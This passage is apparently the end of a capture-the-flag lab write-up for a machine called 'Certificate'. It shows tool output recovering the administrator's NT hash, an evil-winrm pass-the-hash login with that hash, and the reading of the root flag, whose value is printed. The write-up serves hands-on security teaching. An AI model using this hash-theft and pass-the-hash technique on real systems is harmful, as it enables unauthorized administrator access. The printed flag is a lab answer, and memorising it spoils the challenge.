                [*] Wrote credential cache to 'administrator.ccache'
                [*] Trying to retrieve NT hash for 'administrator'
                [*] Got hash for 'administrator@certificate.htb': aad3b435b51404eeaad3b435b51404ee:d804304
                519bf0143c14cbf1c024408c6


              Now let us connect as administrator

                evil-winrm -i 10.10.11.71 -u Administrator -H d804304519bf0143c14cbf1c024408c6

                Evil-WinRM shell v3.7


                Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_d
                etection_proc' for module Reline


                Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#
                Remote-path-completion

                Info: Establishing connection to remote endpoint
                *Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../desktop
                *Evil-WinRM* PS C:\Users\Administrator\desktop> dir



                  Directory: C:\Users\Administrator\desktop



                Mode                LastWriteTime      Length Name
                ----           -------------        ------ ----
                -ar---     6/21/2025 3:22 AM               34 root.txt



                *Evil-WinRM* PS C:\Users\Administrator\desktop> type root.txt
                37ca48be5eae8bd1256a0bda4c5d5904
                *Evil-WinRM* PS C:\Users\Administrator\desktop>




Certificate                                                                                                        20
